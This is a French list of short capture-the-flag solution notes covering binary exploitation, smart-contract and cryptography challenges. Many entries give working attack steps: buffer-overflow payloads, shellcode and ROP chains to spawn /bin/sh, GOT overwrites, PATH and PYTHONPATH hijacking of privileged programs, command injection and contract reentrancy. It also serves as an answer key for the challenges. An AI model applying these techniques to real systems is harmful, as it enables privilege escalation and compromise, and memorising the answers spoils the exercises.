- **Bizz Fuzz — newline et compteur** : sans le `\n` laissé par le `scanf` précédent, le `fgets` suivant lit une ligne vide et l'overflow disparaît ; le déroulement attend 102 tours `play` → conserver ce newline dans l'entrée et vérifier le compteur avec `b *0x8049261` sur l'ELF i386 non-PIE.
- **Shellcode filtré** : le filtre insère des NOP selon `i%4` → écrire un shellcode 32 bits composé d'instructions de 2 octets et placer les NOP exactement aux positions imposées par le filtre.
- **Unsubscriptions Are Free** : `free(user)` est suivi d'une réallocation du même chunk sans remise à NULL → conserver le pointeur, réallouer la taille identique et réécrire la structure libérée pour obtenir un use-after-free.
- **SaaS — seccomp** : le flag est dans un global `.bss`, la zone est mmap RWX et seccomp n'autorise que `write(1, ...)` → déposer un shellcode minimal qui lit le global et l'écrit sur stdout, sans tenter de spawn de shell.
- **Lockdown-horses** : seccomp interdit tout shell mais le format string donne une primitive de lecture → utiliser uniquement les conversions `%s`/`%p` pour lire la mémoire cible et reconstituer la chaîne voulue.
- **Fermat-strings** : `atoi(A)` satisfait le garde-fou numérique mais `A` est réinjecté tel quel dans `printf(buffer)` → faire passer le contrôle avec un préfixe décimal puis placer les directives de format dans la suite de la même entrée.
- **Clutter-overflow** : une variable locale précède le buffer et doit valoir `0xdeadbeef` → remplir le buffer jusqu'à cette variable et écrire la valeur attendue en little endian.
- **Befunge — boucle** : le service exécute du Befunge-93 avec une limite de caractères → écrire une vraie boucle avec les sauts bidimensionnels au lieu de dérouler l'exploit ligne par ligne.
- **vr-school** : le challenge fournit source et Dockerfile → reproduire le binaire localement, identifier le flux non borné à partir du source puis valider le payload contre l'instance distante.
- **basic-file-exploit** : le programme écrit puis relit un fichier dont le nom est choisi par l'utilisateur → envoyer l'entrée `0` déclenchant le chemin qui affiche directement le contenu visé.
- **buffer overflow 0** : le source montre un `strcpy` sans borne → envoyer une chaîne assez longue pour écraser le tampon et provoquer le SIGSEGV qui révèle la sortie attendue.
- **buffer overflow 1** : l'énoncé « Control the return address » sur un ELF 32 bits → calculer l'offset avec un motif cyclique puis remplacer l'adresse de retour par celle de la fonction `win`.
- **buffer overflow 2** : l'énoncé demande aussi de contrôler les arguments → placer les deux paramètres attendus sur la pile après l'adresse de retour, dans l'ordre de la convention i386.
- **buffer overflow 3** : un canary est activé → lever le canary octet par octet en observant si le programme continue, puis envoyer le canary complet suivi de l'adresse de la fonction gagnante.
- **CVE — recherche** : l'énoncé décrit le premier RCE de 2021 dans le spouleur d'impression Windows → identifier PrintNightmare et soumettre son identifiant au format demandé <REDACTED>.
- **flag leak** : le binaire affiche une histoire et accepte une chaîne de format → utiliser `%20$s` pour lire directement la chaîne stockée à cet index de la pile.
- **function overwrite** : le tableau `fun[num1]` accepte un index négatif → fournir un index décalé de -310 pour écraser le pointeur de vérification puis court-circuiter le contrôle.
- **ropfu** : binaire statique 32 bits sans libc dynamique → chaîner `read` pour écrire `/bin/sh` dans une zone writable puis `int 0x80` avec `execve` sur cette chaîne.
- **RPS — strstr** : le programme compare avec `strstr` au lieu d'une égalité → répondre avec une chaîne contenant le coup attendu en sous-chaîne pour enchaîner les cinq victoires.
- **Solana — index hors limites** : les dépôts sont indexés par blocs de `0x10` octets dans un buffer de `0x280 * 0x10 = 0x2800` → soumettre l'index `0x280` pour lire au-delà de la zone prévue.
- **Solana — serialization** : `mmap` des paramètres mappe tout le buffer d'entrées dans une seule région `MM_INPUT_START` → lire les champs qui suivent la sérialisation (`rent_epoch`, puis les champs du compte suivant) depuis cette région.
- **Solana — compte ledger** : la lecture déborde sur les métadonnées du compte voisin → créer soi-même le compte `ledger` avec zéro octet de données pour contrôler les champs adjacents.
- **Solana — linker BPF** : le service exécute un objet eBPF sans linker fourni → écrire un linker maison (~300 lignes de Python) résolvant `sol_log_`, `sol_log_64_` et `sol_invoke_signed_c`.
- **Solana — dérivation de clés** : aucune bibliothèque Solana n'est disponible côté client → implémenter base58 et `find_program_address` en Python pur avec décompression ed25519 `x² = (y²-1)/(dy²+1)`.
- **Solana — client** : l'instance s'obtient via `_z_start2.py 302` → lancer `python client.py --host <hôte> --port <port> --mode 0 --amount 0x10000 --index 0x280`.
- **Stack cache** : la fonction UnderConstruction laisse le flag sur la pile → effectuer le ret2win puis vider les `%p` non initialisés pour récupérer les mots laissés sur la pile.
- **wine — PE32** : le binaire est un PE32 i386 et `lea -0x88(%ebp),%eax` place le buffer à `ebp-0x88` → envoyer `payload = b"A"*140 + p32(0x40151c)` depuis `_z_317_pwn.py <hôte> <port>`.
- **x-sixty-what** : l'énoncé « Overflow x64 code » sur un binaire 64 bits → remplir 72 octets puis écraser l'adresse de retour avec celle de la fonction gagnante.
- **babygame01** : une case « has flag » est adjacente à la carte → déplacer le joueur hors des limites pour écraser cet octet et débloquer l'affichage.
- **babygame02** : le binaire ELF 32 bits non strippé passe par un PTY canonique avec écho, ce qui coupe un payload envoyé d'un bloc → échelonner les touches une par une en attendant la mise à jour de la carte.
- **Hijacking Python** : un script exécuté avec des droits élevés importe `base64` depuis le répertoire courant → déposer un module `base64.py` hostile dans un chemin précédent dans `PYTHONPATH` pour exécuter du code au prochain lancement.
- **Horsetrack — safe-linking** : glibc 2.33 active le safe-linking du tcache et l'exploit échoue dans environ 8 % des cas → vérifier que la fuite de la valeur secrète est cohérente avant de calculer les pointeurs encodés, puis relancer si nécessaire.
- **Horsetrack — octets PTY** : le pseudo-terminal interprète certains octets du payload (`0x03`, `0x04`, `0x0a`, `0x0d`, `0x11`, `0x13`, `0x15`, `0x16`, `0x1a`, ...) → retirer ces valeurs du shellcode/adresses ou les remplacer par des équivalents avant l'envoi.
- **tic-tac** : `txtreader` lit en tant qu'utilisateur privilégié mais refuse les fichiers dont le propriétaire n'est pas l'exécutant → compiler `gcc -O2 rename.c -o rename`, créer un lien avec les bons droits puis soumettre ce chemin au binaire.
- **two-sum** : la condition `n1 > n1 + n2` doit devenir vraie → fournir `n1 = 2147483647` et `n2 = 1` pour faire déborder l'addition signée et la rendre négative.
- **VNE** : une variable d'environnement `SECRET_DIR` est interpolée dans une commande shell → connecter en SSH puis.positionner cette variable avec une chaîne contenant des métacaractères de commande avant de lancer le binaire.
- **Local Target** : l'énoncé « Smash the stack » et le source montrent une variable locale juste après le tampon → déborder cette variable locale pour écraser la valeur de contrôle sans toucher au retour.
- **Picker IV** : le programme saute à une adresse fournie par l'utilisateur → repérer l'entrée qui alimente le pointeur d'appel et lui passer l'adresse de la fonction gagnante.
- **format string 0** : le menu demande une chaîne affichée par `printf` → provoquer un SIGSEGV contrôlé par une directive d'écriture et laisser le handler afficher la réponse.
- **format string 1** : le menu « secret » doit être trouvé → dumper la pile avec `echo $(python3 -c 'print("1:%lx.2:%lx....16:%lx")') | ./format-string-1`, repérer les mots hexadécimaux puis les reconvertir avec `echo <REDACTED> | xxd -r -p | rev` ; balayer les index car ils changent avec la taille de l'entrée et éviter les espaces (scanf("%1024s") tronque).
- **heap 2** : un pointeur de fonction réside dans un chunk adjacent à côté d'un champ libre → déborder le champ pour remplacer ce pointeur par celui de la fonction voulue.
- **heap 0** : l'énoncé « Are overflows just a stack concern ? » et le source montrent deux allocations contiguës → remplir le premier buffer au-delà de sa taille pour écraser les métadonnées et le contenu du second.
- **heap 1** : l'énoncé « Can you control your overflow ? » → choisir la taille d'allocation qui place exactement la cible après le buffer, puis n'écrire que les octets nécessaires pour toucher la variable voulue.
- **heap 3** : `free(x)` est appelé sans remettre le pointeur à NULL → réallouer un chunk de même taille et réécrire l'ancienne zone pour exploiter le use-after-free.
- **high frequency troubles** : `gets(&pkt->data)` écrit sans borne à `pkt+8` → envoyer `0x316e0` octets non nuls puis `p64(fake_tcache)` pour atteindre la pile factice ; l'écho s'arrêtant sur le NUL de `gets`, le champ de mode doit faire 6 octets et non 8.
- **babygame03** : les mouvements sont limités et les obstacles terminent la partie instantanément → rejouer la séquence de déplacements `b'd'*13+b'w'*6+b'a'*10+b's'` pour amener le joueur à la case visée sans collision.
- **format string 2** : la lecture seule ne suffit pas → utiliser `%hn` avec une adresse cible pour écrire deux octets et modifier la variable de contrôle.
- **format string 3** : la GOT est writable et `puts` est appelé après le format → remplacer l'entrée GOT de `puts` par `system` et faire traiter à la fonction une chaîne `/bin/sh`.
- **Echo Valley** : la fonction écho renvoie la chaîne soumise à `printf` → employer un write-what-where pour écraser l'adresse de retour avec la fonction gagnante.
- **handoff** : après chaque `fgets`, `$rax` pointe sur le buffer cible car `fgets` renvoie son argument → chaîner `add rdi, 64-9` pour placer `/bin/sh` en fin de buffer, `xor rsi,rsi`, `xor rdx,rdx`, puis `b'\xeb\x06' + b'\x90'*6`, `sub rax,0x2CC; jmp rax`, padding et `p64(0x40116c)` ; le tout avec la chaîne doit tenir dans 64 octets.
- **hash-only-1** : le binaire setuid appelle `md5sum` sans chemin absolu → placer un exécutable nommé `md5sum` dans un répertoire contrôlé et le faire précéder dans `PATH`.
- **hash-only-2** : un rbash restreint bloque les commandes → invoquer explicitement `bash` puis refaire le détournement de `PATH` sur l'appel externe du binaire privilégié.
- **PIE TIME** : le binaire est PIE mais l'énoncé signale un simple décalage → calculer l'offset entre l'adresse de retour et la fonction gagnante dans le même binaire, puis écraser uniquement les octets bas de l'adresse.
- **PIE TIME 2** : la base PIE est aléatoire → fuir une adresse de code via le format string, en déduire la base, puis sauter à l'adresse de la fonction visée.
- **seed-sPRiNG** : la graine est `srand(time(0))` et le service annonce l'heure → reproduire la suite pseudo-aléatoire localement avec cette graine et soumettre les 30 valeurs prédites.
- **Input Injection 1** : un buffer de commande est passé à `system()` → déborder la variable voisine jusqu'à remplacer totalement la chaîne exécutée par la commande choisie.
- **command injection** : un champ alloué sur le tas alimente la commande de `system()` → déborder depuis le chunk adjacent pour écraser ce champ avec la commande voulue.
- **sice_cream** : le payload `pay0` qui forge une taille échoue à cause du pointer guard rétroporté 2.24 → neutraliser la séquence `mov rax,[rdi+0xe8]; ror rax,0x11; xor rax,fs:0x30` avant d'envoyer l'exploit via le script de contrôle distant.
- **Quizploit** : `char buffer[0x15]` reçoit `fgets(buffer, 0x90, stdin)` soit jusqu'à 143 octets → remplir 21 octets puis le padding jusqu'au retour, récupérer `win` avec `objdump -d vuln | grep '<win>'` ou `ELF('./vuln').sym['win']` ; `fgets` ne lit que `n-1` caractères.
- **offset-cycle** : le décalage varie et le temps est limité → préparer un script qui calcule l'offset puis envoie immédiatement l'adresse de la fonction gagnante dès la connexion.
- **Echo Escape 2** : un `fgets` sans borne écrit une ligne dans un petit buffer → remplir exactement 44 octets de padding puis écraser l'adresse de retour.
- **offset-cycleV2** : `checksec` ne donne pas l'offset buffer→retour et un canary est dérivé du préfixe <REDACTED> du flag → repérer l'offset avec un motif cyclique puis envoyer `payload = b'A'*offset + p64(jmp_rsp) + asm(shellcraft.sh())` via `p.sendline(payload)`, le shellcode étant juste après le saut.
- **tea-cash** : la tcache se comporte en LIFO avec des chunks contigus → libérer les chunks dans l'ordre qui place la cible en tête de free list, puis réallouer pour récupérer un pointeur sur la zone visée.
- **zero_to_hero** : glibc 2.29 affiche un leak libc au démarrage égal à `libc_base + 0x52fd0` (vérifiable avec `objdump -T libc.so.6`) et cache une fonction gagnante → en déduire la base, puis provoquer un off-by-null suivi d'un double free tcache pour détourner un pointeur vers cette fonction.
- **Binaire · stack overflow** : `read()` sans borne dans un buffer de 40 octets (Echo Escape 1) → déterminer l'offset avec un motif cyclique puis écraser l'adresse de retour par la fonction gagnante ; `cyclic(200)` sous pwntools et `pack(adresse, 32)` en little endian.
- **Binaire · PIE / contrôle de flux** : menus de routes et binaire PIE avec une fonction `win` (Pizza Router) → repérer l'indice de `reroute` qui détourne l'exécution, calculer l'adresse de `win` depuis la base PIE plutôt qu'en dur ; `objdump -d router | grep -A3 '<win>:'` et breakpoint gdb sur l'indice 0.
- **Binaire · heap overflow** : `strcpy` sans limite dans un petit buffer heap suivi d'un pointeur de callback appelé à la sortie (Heap Havoc) → déborder le chunk pour remplacer le callback par `winner` avec une adresse de données valide en argument ; `objdump -d vuln | grep -A2 '<winner>:'`, `objdump -s -j .data vuln | head`, `break *<adresse winner>` sous gdb.
- **Binaire · format string + ret2libc** : `printf(entrée)` contrôlable, canary et ASLR actifs (Guessing Game 2) → lire le canary et une entrée de la GOT avec `%p`, construire un ROP 32 bits qui conserve le canary puis appelle `system` ; `pwn.remote(<hôte>, <port>)`.
- **Binaire · PRNG prévisible** : `rand()` appelé sans `srand` sur binaire statique (Guessing Game 1) → rejouer la séquence avec la même libc via ctypes pour gagner le jeu, puis ROP syscall `execve` avec les gadgets statiques ; `ROP(elf).execve(...)` de pwntools.
- **Blockchain · access control** : `changeOwner` sans vérification de `msg.sender` (Access_Control) → appeler la fonction depuis le compte attaquant puis lire le getter réservé au propriétaire ; `cast send <contrat> 'changeOwner(address)' <compte>` puis `cast call <contrat> '<getter>()'`.
- **Blockchain · front-running** : coffre débloqué par le pré-image d'un hash et bot victime qui soumet la réponse (Front_Running) → surveiller le mempool, copier le calldata du bot et soumettre `unlock(preimage)` avec des frais plus élevés pour passer avant ; `cast send --gas-price <valeur> ...` puis vérifier l'état `unlocked`.
- **Blockchain · réentrance** : `withdraw()` transfère avant de mettre à jour le solde (Reentrance) → contrat attaquant dont `receive()` rappelle `withdraw()` jusqu'à vider le coffre, puis appeler le getter du flag ; boucle `while address(vault).balance > 0` dans `receive()`.
- **Blockchain · overflow uint256** : Solidity 0.6 sans SafeMath et solde incrémenté sans borne (Smart_Overflow) → faire boucler le solde autour de 2^256 pour satisfaire la condition puis déclencher le flag ; envoyer `2**256-1` puis le montant cible via `cast send`.
- **Crypto · images** : deux PNG de même taille au contenu bruité (Pixelated) → additionner les canaux pixel par pixel modulo 256 pour révéler le message ; `numpy.clip(a.astype(int)+b.astype(int),0,255).astype('uint8')`.
- **Crypto · RSA désordonné** : service interactif renvoyant des paramètres RSA désassemblés (Scrambled: RSA — Cryptography) → réassocier n, e et c d'après le source, calculer φ(n), d puis déchiffrer ; `long_to_bytes(pow(c, pow(e,-1,(p-1)*(q-1)), n))`.
- **Crypto · Playfair 6x6** : digrammes sur alphabet de 36 caractères avec clé annoncée en clair (Play Nice) → construire la grille 6x6, appliquer la règle du rectangle à chaque paire et retirer le bourrage ; script Python de déchiffrement par paires.
- **Crypto · RSA-CRT / treillis** : paramètres CRT avec petits exposants privés et source fournie (It's Not My Fault 2 — Cryptography) → monter la réduction de treillis, installer python-flint et paralléliser les 8 réductions avec un contexte fork explicite ; `pip3 install --break-system-packages python-flint`, `mp.get_context("fork")`.
- **Crypto · Coppersmith** : exposant public petit et message court (It's Not My Fault 1) → chercher la petite racine de `x^e - c mod n` par LLL puis convertir la racine en texte ; `small_roots(X=2**bits, beta=1)`.
- **Crypto · OTP réutilisé** : keystream aligné sur un compteur qui revient à zéro (Easy Peasy) → XORer le début connu du clair avec le chiffre pour extraire le keystream, attendre le retour du compteur et réappliquer ce même flux ; `xor(c, connu)`.
- **Crypto · oracle de compression** : service qui compresse secret+entrée et révèle la longueur (Compress and Attack) → deviner le secret octet par octet en ajoutant un préfixe candidat et en retenant celui qui réduit le plus la taille compressée ; boucle `nc` avec `len(compress(devinette+entree))`.
- **Crypto · chiffrement maison 64 bits** : blocs de 8 octets, cinq sous-clés, inversion de bits `g` et relation `A XOR B = A+B` pour valeurs paires (Clouds) → récupérer `o_i = k_i|1` par paires de clairs XORés, puis `k_1` avec `P XOR 2^63` et vérifier `k_i|1 == o_i` ; `python3 <solveur>.py selftest 2048` puis `python3 <solveur>.py <hôte> <port> 2048`.
- **Crypto · meet-in-the-middle** : double DES avec deux clés inconnues et couple clair/chiffré connu (Double DES) → construire les tables des `E_k(P)` puis chercher les `D_k(C)` correspondants, confirmer avec un second couple ; `openssl enc -des-ecb -K <hex> -nopad` en boucle.
- **Crypto · encodages** : chaîne base64 terminée par `=` puis texte illisible (Mod 26) → décoder la base64 et appliquer ROT13 ; `base64 -d <fichier> | tr 'A-Za-z' 'N-ZA-Mn-za-m'`.
- **Crypto · Vigenère contraint** : chiffrement répété avec contraintes de format du clair (New Vignere) → déduire la longueur de clé puis chaque octet de clé à partir du préfixe connu et de l'alphabet autorisé, déchiffrer et itérer ; `k_i = (c_i - p_i) mod 26`.
- **Crypto · oracle RSA** : oracle qui déchiffre tout sauf le chiffre du flag (No Padding, No Problem) → blindage multiplicatif `c' = c * r^e mod n`, interroger puis déblindage par `r^-1` ; `pow(r,e,n)` et `resultat * pow(r,-1,n) % n`.
- **Crypto · base16 + César** : chaîne hexadécimale courte sur alphabet réduit (New Caesar) → décoder en base16 puis brute-forcer les 16 décalages en gardant le seul résultat lisible ; `codecs.decode(s,'hex')` puis boucle sur 16 rotations.
- **Crypto · Wiener** : e très grand proche de n avec d petit (Dachshund Attacks) → tester les convergentes de la fraction continue de e/n, en déduire φ(n), résoudre `t^2 - (n-phi+1)t + n = 0` pour p,q puis déchiffrer ; `continued_fraction(e/n)`.
- **Crypto · factorisation** : module RSA petit ou connu de FactordB (Mind your Ps and Qs) → factoriser n, calculer d et déchiffrer ; `factorint(n)` puis `long_to_bytes(pow(c, inverse(e,(p-1)*(q-1)), n))`.
- **Crypto · collision SHA-1** : deux PDF de même empreinte SHA-1 mais de contenus distincts, suffixe imposé de 1000 octets (It is my Birthday 2) → réutiliser des blocs de collision SHA-1 connus comme préfixe, ajouter le même suffixe des deux côtés et vérifier l'égalité des empreintes ; `sha1sum <pdf1> <pdf2>`.
- **Crypto · petit exposant** : e petit et `m^e` juste au-dessus de n (Mini RSA) → balayer k et tester la racine e-ième entière de `c + k*n` jusqu'à tomber juste ; `gmpy2.iroot(c+k*n, e)`.
- **Crypto · e/d inversés** : exposant « public » énorme et indice d'inversion des rôles (b00tl3gRSA2) → factoriser n, calculer l'inverse modulo φ(n) de la valeur fournie et l'utiliser comme exposant de déchiffrement ; `pow(c, inverse(e_fourni, phi), n)`.
- **Crypto · clé corrompue** : n et e intacts, d à zéro et p partiellement effacé (corrupt-key-1) → tester FactordB puis Coppersmith avec les bits connus de p pour reconstruire p, q et d ; `small_roots(X=2**bits_manquants, beta=0.5)`.
- **Crypto · XOR multiple** : empilement de boucles XOR et de chaînes connues en clair (XtraORdinary) → annuler les couches par XOR avec les valeurs connues, identifier la longueur de clé répétée puis crib-drag ; `xor(xor(ct, connu1), connu2)`.
- **Crypto · facteurs partagés** : trois modules RSA et trois chiffrements (triple-secure) → PGCD croisés des modules pour obtenir les facteurs communs, factoriser chaque n puis déchiffrer les trois ; `math.gcd(n1, n2)` et `math.gcd(n2, n3)`.
- **Crypto · Morse filaire** : suite d'impulsions courtes et longues sur le fil (Tapping) → seuiller la durée des signaux, mapper court=point et long=tiret, séparer les lettres par les pauses ; décodeur Morse local.
- **Crypto · substitution bruitée** : même texte chiffré plusieurs fois avec des substitutions légèrement différentes et guide orthographique fourni (spelling-quiz) → aligner les versions et voter à la majorité par position, contrôler avec le dictionnaire ; `Counter(colonne).most_common(1)`.
- **Crypto · Coppersmith Howgrave-Graham** : bits connus de p et module n (corrupt-key-2) → poser le polynôme à petite racine sur les bits manquants, réduire le treillis pour retrouver p puis d ; `small_roots(X=2**bits_inconnus, beta=0.5)`.
- **Crypto · racine cubique** : exposant 3 et message assez court pour ne pas dépasser n (college-rowing-team) → racine entière directe du chiffre avant conversion en texte ; `gmpy2.iroot(c, 3)`.
- **Crypto · modulo 37** : liste de nombres et alphabet de 37 caractères (basic-mod1) → réduire chaque nombre modulo 37 et l'utiliser comme index dans l'alphabet ; `''.join(alphabet[n % 37] for n in nums)`.
- **Crypto · inverse modulaire** : nombres à réduire modulo 41 puis à inverser (basic-mod2) → calculer chaque inverse mod 41 et le mapper sur l'alphabet fourni ; `pow(n % 41, -1, 41)`.
- **Crypto · parallel index + ROT13** : fuite de credentials avec un index pointant vers une ligne et un champ chiffré (credstuff) → lire la ligne désignée puis appliquer ROT13 au mot de passe ; `sed -n '<index>p' <fuite> | tr 'A-Za-z' 'N-ZA-Mn-za-m'`.
- **Crypto · Morse audio** : fichier WAV contenant des bips (morse-code) → extraire l'enveloppe d'énergie, seuiller pour mesurer durées des tons et des silences, décoder ; module `wave` + numpy en RMS, `sox <fichier>.wav -n stat`.
- **Crypto · DH backdooré** : paramètres Diffie-Hellman avec p-1 très lisse et générateur 3 (NSA Backdoor) → factoriser p-1 par Pollard p-1, résoudre le log discret par Pohlig-Hellman modulo chaque facteur puis recombiner par CRT ; `sympy.discrete_log(p, h, 3)`.
- **Crypto · transposition** : texte dont les motifs indiquent quatre rails (rail-fence) → écrire le chiffre en zigzag sur quatre lignes et lire ligne par ligne ; balayage du nombre de rails de 2 à 8.
- **Crypto · récurrence linéaire** : fonction récursive avec indice cible énorme (Sequences) → construire la matrice compagnon et l'élever à la puissance n en O(log n) puis multiplier le vecteur initial ; `M = Matrix(...)` puis `(M**n)[0]*v`.
- **Crypto · Vigenère à clé dérivée** : clair connu en début de phrase et chiffrement Vigenère (la cifra de) → calculer la clé répétée par soustraction du clair connu puis déchiffrer la suite ; `k_i = (c_i - p_i) % 26`.
- **Crypto · substitution avec clé** : alphabet de substitution placé en tête du message (substitution0) → inverser le mapping et traduire le reste ; `str.maketrans(alphabet_chiffre, alphabet_clair)`.
- **Crypto · réutilisation de clé** : message presque identique au précédent avec le même schéma de substitution (substitution1) → réappliquer le mapping déjà retrouvé et combler les lacunes par analyse de fréquences ; `table = str.maketrans(...)`.
- **Crypto · hill-climbing quadgrammes** : substitution monoalphabétique sans ponctuation ni indice de clé (substitution2) → scorer chaque permutation par log-probabilité de quadgrammes et échanger deux lettres tant que le score monte, avec un crib issu des messages précédents ; script hill-climb + `quadgrams.txt`.
- **Crypto · drapeaux maritimes** : image de drapeaux de signalisation ICS (Flags) → identifier chaque drapeau dans l'alphabet international puis lire les lettres correspondantes ; table ICS et `convert <image> -crop ...`.
- **Crypto · n + p+q** : module n et somme s=p+q fournis (Sum-O-Primes) → résoudre `t^2 - s*t + n = 0`, en déduire p, q puis d et déchiffrer ; `disc = isqrt(s*s - 4*n)`, `p = (s+disc)//2`.
- **Crypto · transposition par blocs** : message corrompu par blocs de trois et premier mot de trois lettres imposé (transposition-trial) → tester les six permutations de chaque triplet et garder celles qui forment des mots valides ; `itertools.permutations(bloc)`.
- **Crypto · Pollard p-1** : générateur produisant des nombres très lisses (Very Smooth) → élever 2 à la puissance du PPCM des petits nombres modulo n et calculer le PGCD avec n ; `gcd(pow(2, factorial(B), n) - 1, n)`.
- **Crypto · Vigenère à clé connue** : ciphertext et clé donnée dans l'énoncé (Vigenere) → soustraire la clé répétée aux lettres du chiffre modulo 26 ; `chr((ord(c)-ord(k)+26)%26+65)`.
- **Crypto · stéganographie + Atbash** : JPEG avec charge utile cachée et indice « hide and seek » (HideToSee) → extraire avec steghide (passphrase vide) puis appliquer Atbash ; `steghide extract -sf <image> -xf <sortie>` puis `tr 'A-Za-z' 'ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba'`.
- **Crypto · CPA** : service AES acceptant 16 octets de plaintext et traces de consommation (PowerAnalysis: Warmup) → corréler, pour chaque octet de clé, le poids de Hamming de la sortie S-box avec les traces et garder le meilleur candidat ; `numpy.corrcoef(hw(sbox[p^k]), traces)`.
- **Crypto · CPA avec peu de traces** : jeu de traces fourni et nombre de mesures limité (PowerAnalysis: Part 1) → aligner et moyenner les traces disponibles puis exploiter tous les couples clair/chiffre de l'archive pour la corrélation ; boucle sur 256 hypothèses par octet avec `corrcoef`.
- **Crypto · oracle de fuite 1 bit** : service qui divulgue un bit par chiffrement (PowerAnalysis: Part 2) → formuler ce bit comme fonction d'un octet de clé (parité ou poids de Hamming), interroger beaucoup de plaintexts choisis puis résoudre par corrélation ; script `nc` en boucle.
- **Crypto · CSR** : fichier PEM de type Certificate Signing Request (ReadMyCert) → afficher les champs et lire le sujet, notamment le Common Name ; `openssl req -in <fichier>.csr -noout -text`.
- **Crypto · ROT13** : fichier texte illisible mais avec des motifs de mots reconnaissables (rotation) → appliquer ROT13 et vérifier le format attendu ; `tr 'A-Za-z' 'N-ZA-Mn-za-m' < encrypted.txt`.
- **Crypto · variante RSA maison** : service avec source `chal.py` et schéma « SRA » (SRA — Cryptography) → repérer dans le source l'écart au RSA (rôles de e et d inversés), factoriser n, calculer l'inverse de l'exposant fourni modulo φ puis déchiffrer ; `pow(c, inverse(e, phi), n)`.
- **Crypto · substitution multiple** : texte avec espaces conservés mais caractères remplacés par couches successives (waves over lambda) → analyser les fréquences et les motifs de mots, itérer le mapping substitutif jusqu'à obtention d'un texte lisible ; solveur de substitution local.
- **Crypto · géolocalisation** : message contenant des noms de villes ou de lieux (Mr-Worldwide) → identifier le pays de chaque lieu et concaténer les initiales dans l'ordre ; table de correspondance ville→pays.
- **Crypto · chiffre cyclique à retour cubique** : encodeur avec permutation cyclique et fonction cubique sur l'entrée (C3) → exécuter l'encodeur localement pour mesurer la période, inverser la permutation puis résoudre la relation cubique ou brute-forcer le petit domaine ; script d'inversion du cycle.
- **Crypto · DH + XOR + division** : script mêlant échange Diffie-Hellman, XOR et division entière (Custom encryption) → calculer le secret partagé à partir des valeurs publiées, reproduire le flux XOR puis retrouver les octets perdus par la division en testant les restes ; réimplémenter `decode()` en Python.
- **Crypto · encodage custom / polynômes** : schéma d'encodage maison avec calculs polynomiaux lents (flag_printer) → transcrire les opérations avec python-flint pour accélérer l'inversion puis valider le format imprimable ; `pip3 install --break-system-packages python-flint`.
- **Crypto · couches d'encodage** : fichier à deux couches base64 suivies d'un César (interencdec) → décoder deux fois puis brute-forcer les 26 décalages avec un score de langue ; `base64 -d <fichier> | base64 -d | python3 <brute-cesar>.py`.
- **Crypto · oracle RSA + blindage** : oracle de déchiffrement refusant le chiffre du flag (rsa_oracle) → multiplier le chiffre cible par `r^e mod n`, soumettre, puis diviser le résultat par r modulo n ; `openssl rsa -in <clé> -text -noout` pour récupérer n et e.
- **Crypto · OTP additif** : chiffre, clé et table de correspondance fournies (Easy1) → convertir lettres en valeurs avec la table, soustraire la clé modulo la taille de l'alphabet ; `''.join(alpha[(x-k)%len(alpha)] for x in valeurs)`.
- **Crypto · module pair** : n pair dans les paramètres RSA (EVEN RSA CAN BE BROKEN???) → poser p=2, q=n/2, φ=q-1 puis déchiffrer ; `d = pow(e, -1, n//2 - 1)` et `pow(c, d, n)`.
- **Crypto · chiffre affine + oracle** : oracle d'encryption sur un mot connu et chiffre affine modulo 26 (Guess My Cheese (Part 1)) → résoudre a et b avec deux couples clair/chiffre ou brute-forcer les 312 clés valides et comparer à la sortie de l'oracle ; boucle sur a premier avec 26 et b de 0 à 25.
- **Crypto · hash avec sel** : SHA-256 affiché à chaque connexion et saisie d'un nom, hash calculé en minuscules mais réponse sensible à la casse (Guess My Cheese (Part 2)) → brute-forcer le dictionnaire dans la même connexion avec `lower()` puis renvoyer la casse d'origine ; `hashlib.sha256(candidat.lower().encode()).hexdigest() == annonce`.
- **Crypto · craquage de hash** : fichier de hashes faibles et message protégé (hashcrack) → identifier la famille par la longueur (MD5, SHA-1, SHA-256) et lancer un wordlist avec john ou hashcat ; `john --format=raw-md5 <fichier> --wordlist=<liste>`.
- **Crypto · réutilisation de nonce** : deux couples (chiffre, tag) ChaCha20-Poly1305 avec plaintexts connus dans le source (ChaCha Slide) → déduire le keystream par `C1 XOR P1`, en extraire la clé Poly1305 sur les premiers 32 octets puis forger le tag du troisième blob ; vérifier `C1 XOR C2` puis calculer le tag avec `cryptography`.
- **Crypto · radio / faille de protocole** : contrôleur qui ne vérifie pas l'expéditeur et ne vide pas son buffer (Ricochet (Crypto / Radio)) → injecter dans le buffer du robot une suite alternée `ack` / `resp` avec numéros de séquence croissants pour avancer le protocole et diriger le robot ; rejouer via le client radio fourni.
- **Crypto · racine e-ième exacte** : grands facteurs mais message élevé à e sans dépassement de n (Crack the Power) → racine entière directe du chiffre puis conversion en bytes ; `gmpy2.iroot(c, e)`.
- **Crypto · Pollard rho** : certificat RSA avec module faible (john_pollard) → extraire n et e du certificat, factoriser par rho puis déchiffrer ; `openssl x509 -in <cert> -noout -modulus` puis `factorint(n)`.
- **Crypto · quiz interactif** : service posant des questions RSA (rsa-pop-quiz) → calculer les réponses à la volée avec `pow`, `inverse`, `isprime`, `factorint` et automatiser les prompts avec pwntools ; `pwn.remote(<hôte>, <port>)`.
- **Crypto · ROT13** : texte court visiblement décalé de treize lettres (13) → appliquer ROT13 et contrôler le format ; `tr 'A-Za-z' 'N-ZA-Mn-za-m' < <fichier>`.
- **Crypto · César** : fichier `data.enc` avec texte décalé (caesar) → essayer les 26 décalages et classer par score de fréquence anglaise ; `python3 <brute-cesar>.py data.enc`.
- **Crypto · A1Z26** : image avec nombres séparés par des espaces entre accolades (The Numbers) → convertir chaque nombre en lettre en soustrayant 1 à l'index (A1Z26 commence à 1, Python à 0) et conserver la casse et les accolades ; `alphabet[n-1]`.
- **Crypto · algèbre GF(2)** : AES remplacé par des opérations linéaires dans `chall.py` avec `output.txt` (Black Cobra Pepper) → modéliser les rounds comme système affine sur les bits et résoudre par élimination gaussienne ; `galois.GF(2)` ou matrice GF(2) + `solve`.
- **Crypto · RSA multiprime** : module produit de quatre facteurs premiers (ClusterRSA) → factoriser n, calculer φ comme produit des `p_i - 1`, en déduire d puis déchiffrer ; `sympy.factorint(n)`.
- **Crypto · LFSR → AES** : registre à décalage générant la clé AES (cryptomaze) → reconstruire l'état initial et les taps à partir de la sortie par Berlekamp-Massey ou inversion, régénérer la clé puis déchiffrer ; `openssl enc -d -aes-128-ecb -K <clé dérivée>`.
